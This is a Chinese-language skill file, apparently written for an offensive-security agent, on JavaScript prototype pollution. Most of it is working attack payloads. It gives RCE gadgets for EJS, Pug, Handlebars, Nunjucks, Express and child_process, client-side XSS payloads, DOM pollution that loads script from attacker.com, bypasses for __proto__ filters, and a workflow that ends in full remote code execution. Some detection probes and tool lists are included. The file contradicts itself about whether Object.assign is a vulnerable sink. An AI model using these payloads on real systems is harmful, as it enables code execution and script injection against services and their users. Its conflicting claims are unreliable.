---
name: prototype-pollution
description: >-
  原型链污染——输入合并进对象（深合并、lodash.merge、qs、Object.assign、YAML→object）时用；探测 __proto__/constructor.prototype，升级 gadget/RCE。
category: web
layer: technique
tags: [technique, web, prototype, pollution]
---

# 原型污染 — 合并汇聚点、RCE 与 gadget 利用

> 端到端：§8 基础（合并汇聚点分级、两条路径、探测）先读；§1–§7 升级利用（模板引擎 RCE、child_process gadget、客户端 gadget、过滤绕过、黑盒检测）。本文件取代旧"基础+进阶"组合。

## 0. 相关路由
- **本技能 §8** — PP 基础、合并汇聚点分级、基础探测（§1 之前阅读）
- [ssti-server-side-template-injection](../ssti-server-side-template-injection/SKILL.md) — 模板引擎 RCE 上下文
- [xss-cross-site-scripting](../xss-cross-site-scripting/SKILL.md) — 客户端 PP gadget 实现 XSS
进阶：[KNOWN_GADGETS.md](./KNOWN_GADGETS.md) 按框架/库整理的完整 gadget 表（被污染属性、触发条件、影响、受影响版本）。

## 1. 服务端 PP → RCE
1.1 child_process.spawn/fork 未显式指定 env/shell 时从 Object.prototype 继承：
```javascript
const { execSync } = require('child_process');
execSync('ls');
Object.prototype.shell = '/proc/self/exe';
Object.prototype.argv0 = 'console.log(require("child_process").execSync("id").toString())//';
Object.prototype.NODE_OPTIONS = '--require /proc/self/cmdline';
```
```json
{"__proto__": {"shell": "node", "NODE_OPTIONS": "--require /proc/self/cmdline"}}
```
1.2 EJS render() 从对象读 opts，污染 outputFunctionName 注入编译模板：`{"__proto__": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');s"}}` → 编译含 `var x;process.mainModule.require('child_process').execSync('id');s = "";` → RCE。污染后任意 EJS res.render() 触发。
1.3 Pug 编译器读 block：
```json
{"__proto__": {"block": {"type": "Text", "val": "x]);process.mainModule.require('child_process').execSync('id');//"}}}
{"__proto__": {"self": true, "line": "x]});process.mainModule.require('child_process').execSync('id');//"}}
```
1.4 Handlebars 检查 AST 节点的 type/program：
```json
{"__proto__": {"type": "Program", "body": [{"type": "MustacheStatement", "path": {"type": "PathExpression", "original": "constructor.constructor('return process.mainModule.require(`child_process`).execSync(`id`)')()","parts": ["constructor","constructor"]}, "params": [], "hash": null}]}}
{"__proto__": {"allowProtoMethodsByDefault": true, "allowProtoPropertiesByDefault": true}}
```
配合 `{{#with this as |obj|}}{{obj.constructor.constructor "return process.mainModule.require('child_process').execSync('id')"}}{{/with}}`
1.5 Nunjucks：`{"__proto__": {"type": "Code", "value": "global.process.mainModule.require('child_process').execSync('id')"}}`
1.6 Express res.render：选项与 app.locals/res.locals 合并：`{"__proto__": {"view options": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');s"}}}`

## 2. 客户端 PP
2.1 jQuery `$.extend(true, {}, userInput)` 深合并：
```javascript
Object.prototype.innerHTML = '<img src=x onerror=alert(1)>';
$('<div>').appendTo('body');
```
2.2 Lodash：
```javascript
_.merge({}, userInput)
_.defaultsDeep({}, userInput)
_.set(obj, path, value)  // path 受控时
Object.prototype.sourceURL = '\u000ajavascript:alert(1)//';
_.template('hello')();
```
2.3 脚本 gadget（从 Object.prototype 读取并执行危险操作的框架路径）：
| 框架 | gadget | 被污染属性 | 影响 |
|---|---|---|---|
| jQuery | $.html()、元素创建 | innerHTML、src | XSS |
| Angular.js | $interpolate | __defineGetter__ | XSS |
| Vue.js | 模板编译 | template、render | XSS |
| Ember.js | 组件渲染 | 各种视图属性 | XSS |
| Backbone.js | _.template | sourceURL | XSS |
2.4 DOM 属性污染：
```javascript
Object.prototype.src = 'https://attacker.com/evil.js';
Object.prototype.href = 'javascript:alert(1)';
Object.prototype.action = 'https://attacker.com/phish';
```

## 3. 检测
黑盒服务端：注入 `{"__proto__":{"polluted":"yes"}}` → GET 检查 "polluted"/行为改变；`{"__proto__":{"toString":1}}`、`{"__proto__":{"valueOf":1}}` → 崩溃/500 说明覆盖；`{"__proto__":{"status":555}}` → 状态码变 555；`{"__proto__":{"content-type":"text/plain"}}` → Content-Type 改变；安全探针 `{"__proto__":{"pptest123":"polluted"}}`。
黑盒客户端：交互后控制台 `Object.prototype.testPollution`（有值→被污染）；自动检测：
```javascript
Object.defineProperty(Object.prototype, '__proto__', {
    set: function(v) { console.trace('PP detected!', v); }
});
```
工具：
| 工具 | 类型 | 用途 |
|---|---|---|
| PPScan | Burp 扩展 | 扫描服务端 PP |
| server-side-prototype-pollution | Burp 扩展（Gareth Heyes） | 进阶服务端 PP 检测 |
| ppfuzz | CLI | URL fragment/query fuzz 客户端 PP |
| ppmap | CLI | 客户端 PP 映射到已知 gadget |

## 4. 绕过 __proto__ 过滤
4.1 constructor.prototype 路径：`{"constructor": {"prototype": {"polluted": "yes"}}}`（替代 `{"__proto__": {"polluted": "yes"}}`）；RCE 变体 `{"constructor":{"prototype":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');s"}}}`。
4.2 方括号变体：`?constructor[prototype][polluted]=yes`、`?__proto__[polluted]=yes`、`?__pro__proto__to__[polluted]=yes`（过滤器只剥离一次 __proto__）。
4.3 JSON key 变体：`{"__proto__": {"a": 1}}`、`{"constructor": {"prototype": {"a": 1}}}`、`{"__proto__\u0000": {"a": 1}}`。
4.4 浅层与深层：Object.assign 不污染（浅拷贝安全）；只有递归/深合并才有漏洞，务必确认合并深度。

## 5. 利用流程
1) 找合并汇聚点（§8.1/§8.2）→ 2) 确认污染：`{"__proto__":{"testxyz":"1"}}` 检查全局出现 → 3) 识别技术栈：Express+EJS→outputFunctionName(1.2)；+Pug→block(1.3)；+Handlebars→type/program(1.4)；Node.js+child_process→shell/NODE_OPTIONS(1.1)；jQuery→DOM(2.1)；Lodash→template/sourceURL(2.2)；未知→系统尝试 KNOWN_GADGETS.md → 4) 构造匹配 gadget 的 RCE/XSS payload → 5) 安全 payload 验证（sleep/DNS 回调）→ 6) 升级完整 RCE。

## 6. 判据速查（原决策树）
- 服务端 + 模板引擎：EJS→outputFunctionName(1.2)、Pug→block(1.3)、Handlebars→type(1.4)、Nunjucks→type(1.5)、未知→逐一试 KNOWN_GADGETS.md。
- 服务端 + child_process→shell+NODE_OPTIONS(1.1)；可能→注入触发错误暴露技术栈。
- 服务端 + 无已知 gadget→status=555、content-type、KNOWN_GADGETS.md 框架匹配。
- 客户端 + jQuery→$.extend 深合并+DOM(2.1)，或 ppmap 自动检测；+Lodash→template sourceURL(2.2)，_.merge 既是汇聚点也是 gadget；+框架(Angular/Vue/Ember)→脚本 gadget(2.3)。
- __proto__ 被过滤→constructor.prototype(4.1)、方括号(4.2)、JSON key 变体(4.3)。
- 未确认→§3 检测。

## 8. 机制与分级笔记
8.1 两条路径不可互换：`__proto__` = `{"__proto__":{"x":1}}`（魔术 key，对剥离敏感）；`constructor.prototype` = `{"constructor":{"prototype":{"x":1}}}`（经构造函数，绕过只拦 __proto__ 的过滤器）。实现与补丁决定哪个生效（Bun/Node 不同，某些 qs 配置禁用 __proto__）——务必两个都测（§4）。
8.2 高优先级汇聚点（出现即转 §3 检测 → §5 利用）：
```text
lodash.merge   lodash.set   lodash.defaultsDeep
deep-extend    hoek.applyToDefaults
Object.assign  JSON.parse → merge   （递归，无 hasOwnProperty 检查）
qs / query-string 带 allowDots / parseArrays
YAML → JSON 转换、GraphQL 变量
```
8.3 工具：
| 项目 | 用途 |
|---|---|
| yeswehack/pp-finder | 源码定位易 PP 的合并点 |
| yuske/silent-spring | 静默 PP 面研究 |
| yuske/server-side-prototype-pollution | 服务端方法论套件 |
| BlackFan/client-side-prototype-pollution | 浏览器端案例与 payload |
| portswigger/server-side-prototype-pollution | Burp 生态配套 |
